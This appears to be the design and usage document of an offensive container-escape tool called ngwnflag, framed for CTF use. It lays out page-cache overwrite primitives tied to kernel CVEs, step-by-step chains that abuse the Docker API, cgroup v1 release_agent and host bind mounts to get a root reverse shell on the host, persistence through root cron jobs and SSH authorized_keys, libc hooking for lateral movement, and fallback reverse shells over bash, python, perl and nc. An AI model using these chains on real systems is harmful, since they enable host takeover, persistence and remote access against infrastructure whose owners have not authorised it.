# 原理与利用链

## 1. PCX 页缓存写原语

`ngwnflag` 内嵌的 PCX 使用三个 Linux 内核缺陷向**文件页缓存**写入数据：

| 后端 | CVE | 原语 | 前置条件 |
| --- | --- | --- | --- |
| `dirtywrap` | CVE-2026-145930 | kTLS splice 页缓存写，任意长度/偏移 | 宿主机支持并允许 kTLS ULP |
| `afalg` | CVE-2026-31431 | AF_ALG `authencesn` 4 字节写 | 宿主机能 bind `authencesn(hmac(sha256),cbc(aes))`，容器默认 seccomp 下普通用户可用 |
| `dirtyfrag` | CVE-2026-43284 | xfrm ESP 4 字节写 | 攻击容器能创建非特权 user/net namespace（默认 Docker seccomp 会拦） |

页缓存写的关键性质：

- 只需要对目标文件有读权限（`open(O_RDONLY)`），不需要写权限；
- 对只读 bind mount 上的文件同样有效，因为修改的是 inode 的 page cache；
- 不改变文件大小，不能扩展文件；写入后读取会立即看到新内容；
- 同一镜像层的多个容器共享 overlay lowerdir 文件 inode，因此可以跨容器修改
  libc / 二进制页缓存。

PCX 原有用法：

- `lpe`：把 setuid-root ELF 入口点前若干字节改成 `setuid(0); execve("/bin/sh")`，
  执行该 setuid 程序即得到容器内 root；shell 退出后写回原字节。
- `inject`：把共享 libc 的 `read()` 入口改成跳转 cave 钩子，同镜像层容器下次调用
  `read()` 时 fork 子进程回连；原进程继续运行。
- `k8s`：覆盖特权 DaemonSet 会执行的二进制入口点，以反弹 shell stub 回连。

## 2. 本项目的扩展：`pcx write`

上游 PCX 只有针对 libc / setuid / k8s 目标的固定模板写入。为了处理 CTF 里常见的
"宿主机文件以只读 bind mount 出现在容器里" 场景，本项目在
`patches/0001-add-write-subcommand.patch` 中复用 `backend_write_verify()` 增加了
通用子命令：

```bash
pcx write --file PATH --offset N \
    (--text STR | --hex HEX | --data-file PATH) \
    [--backend auto|dirtywrap|afalg|dirtyfrag] [--quiet]
```

实现要点：

- 目标文件以 `O_RDONLY` 打开；
- `g_write_path` 指向目标文件，供 dirtyfrag 后端按路径操作；
- 根据 `--backend` 或 `auto` 顺序选择后端，写入后 `pread` 校验；
- 不负责备份/恢复，适用于一次性覆盖或由 `ngwnflag host-mount` 做长度补齐。

`host-mount --overwrite --pad` 会把 payload 补齐到目标文件原始大小：payload 后追加
`\n#` 再用 `#` 填满，覆盖脚本或 cron 文件时剩余旧内容会被注释掉。注意页缓存写不能
扩展文件，payload 比原文件长时只能直接写（需要挂载可写且权限允许）。

## 3. 容器 -> 宿主机逃逸链

### 3.1 Docker socket / Docker API

适用于容器挂载了 `/var/run/docker.sock`、或能访问 TCP Docker API（2375）的靶场。

```text
容器 RCE
  -> GET /version 验证 API
  -> GET /images/json 取一个镜像 ID
  -> POST /containers/create?name=ngwnflag-...
       HostConfig:
         Privileged: true
         PidMode: "host"
         NetworkMode: "host"
         Binds: ["/:/host", "<overlay upperdir 工作目录>:/payload:ro"]
         AutoRemove: true
       Cmd: ["/payload/self","revshell","--lhost",IP,"--lport",PORT,"--host-shell"]
  -> POST /containers/<id>/start
  -> 容器内静态 revshell:
       setns(/proc/1/ns/{mnt,ipc,uts,net})
       chroot("/proc/1/root")
       execve("/bin/sh","-i")
```

要点：

- 新容器自带 `PidMode=host`，`/proc/1` 指向宿主机 init，`setns` 后可进入宿主机
  mount namespace；
- 通过 overlay `upperdir` 把当前容器内的静态二进制映射给新容器，不依赖被创建镜像里
  是否有 shell/工具链；
- 若拿不到 `upperdir`，回退为在容器内写 `/host/tmp/.ngwnflag_rs.sh` 并使用
  bash `/dev/tcp`、python pty、perl socket、nc fifo 多级回连。

### 3.2 cgroup v1 release_agent

适用于 `privileged` 容器或具备 root + `CAP_SYS_ADMIN` 的容器，且宿主机启用 cgroup v1。

```text
root in container
  -> 从 /proc/self/mountinfo 的 overlay 行提取 upperdir
  -> 复制静态 self 到容器 rootfs workdir
  -> host_script = upperdir + workdir + "/cg.sh"
  -> mount("cgroup", cgdir, "cgroup", 0, "<controller>")
  -> mkdir cgdir/x
  -> echo 1 > cgdir/x/notify_on_release
  -> echo host_script > cgdir/release_agent
  -> fork 子进程写入自己 pid 到 cgdir/x/cgroup.procs 后退出
  -> cgroup 变空触发 release_agent，宿主机 root 命名空间执行 cg.sh
  -> cg.sh exec "<host_self>" revshell --lhost IP --lport PORT
```

要点：

- `release_agent` 的路径由**宿主机 mount namespace** 解析，因此必须使用宿主可见
  的文件路径；overlay `upperdir + 容器内绝对路径` 正好满足；
- 逐个尝试 `rdma/memory/devices/freezer/cpuset/...` 控制器，直到能挂载出包含
  `release_agent` 的 cgroup v1 层级；
- 纯 cgroup v2 主机没有 `release_agent`，该路径直接失败。

### 3.3 宿主 bind mount

`host-mount` 解析 `/proc/self/mountinfo` 并分类：

- `root == "/"` 且挂载点非 `/`：很可能是宿主机根目录挂载（`/host`、`/mnt/host`
  等）。若可写，自动写 `<host_root>/etc/cron.d/ngwnflag` 并把静态 self 放到
  `<host_root>/tmp/.ngwnflag_rs`，宿主 cron 每分钟以 root 执行回连。
  `--ssh-key` 可追加宿主机 `/root/.ssh/authorized_keys`。
- `root` 指向宿主机具体路径（`/etc/cron.d/...`、`/root/.ssh/...` 等）的子目录挂载：
  直接写 cron 或公钥，或提示使用 `--overwrite`。
- 只读挂载或权限不允许：通过 `pcx write` 对已有文件做页缓存覆盖（见上节）。

宿主机没有运行 cron 时，可优先考虑：
- 覆盖 `/etc/profile.d/*.sh`、`/etc/bash.bashrc` 等登录脚本；
- 覆盖宿主机定时/自启脚本；
- 改用 Docker socket / cgroup / PCX 横向进入特权容器。

### 3.4 PCX root 提权与横向

非 root 容器里的 `auto` 会：

1. 先看 Docker socket / host mount 是否当前权限就能用；
2. 否则用 PCX `lpe` 覆盖 setuid ELF 入口，把
   `exec <self> auto --lhost ... --lport ... --root-stage --result-file ...`
   通过管道喂给 root shell；
3. root stage 重新执行 Docker socket / cgroup / host mount 模块；
4. 结果通过 result 文件回传父进程，父进程等待 PCX 自动还原页缓存。

`lateral` 直接透传 `pcx inject`，用于共享同一镜像层 libc inode 的容器之间的横向
移动；`probe` 里如果看到同一基础镜像的其他容器（特别是 `[PRIVILEGED]`），优先
考虑这条链。

## 4. 侦察字段与判断

`ngwnflag recon` 重点看：

- `container` / `kubernetes` / `CapEff`：是否 privileged，是否有 `CAP_SYS_ADMIN`；
- `cgroup`：v1 才有 `release_agent`；
- `挂载点`：
  - `[HOST-BIND!]` 宿主机敏感路径；
  - 宿主根挂载 (`host_root=/`)；
  - `overlay upper` 是否存在（决定 Docker socket / cgroup 的主链路是否可用）；
- 运行时套接字：`docker.sock` 是否可读可写（`recon` 会打印权限位）；
- `setuid-root` 与 `pcx backend`：决定能否走 `lpe` 以及哪些写后端可用。

## 5. 失败排查

| 现象 | 可能原因 |
| --- | --- |
| `pcx probe` 报 libc 布局不支持 | 非 x86-64 / 非 glibc / 特殊 libc 版本 |
| 所有后端 unavailable | 内核已修复对应 CVE；或 dirtyfrag 被 seccomp 拦且无 afalg/dirtywrap |
| `pcx write` verify failed | 目标是 tmpfs/proc 等非页缓存文件，或只读限制导致原语不适用 |
| `docker-sock` 401/403 | Docker socket 需要权限；尝试先 `lpe` 到 root，或检查 TLS/代理 |
| cgroup module 失败 | 需要 root + `CAP_SYS_ADMIN` + cgroup v1 |
| 回连没收到 | 出站防火墙；确认 `--lhost` 是靶机能访问的攻击机地址；换端口重试 |
| 镜像没有 revshell 依赖 | 主链路已用 bind 静态 self；回退脚本才依赖 bash/python/nc |

## 6. 清理

- `pcx restore` / `pcx lpe --restore` / `pcx k8s --restore`（丢失备份用 `--clean`）
- 删除宿主机 `/etc/cron.d/ngwnflag`、`/tmp/.ngwnflag_rs`
- `docker rm -f ngwnflag-*`
- 删除容器内 `/tmp/.ngwnflag_<uid>`
- 若在真实比赛环境使用，遵守赛事规则与授权范围。
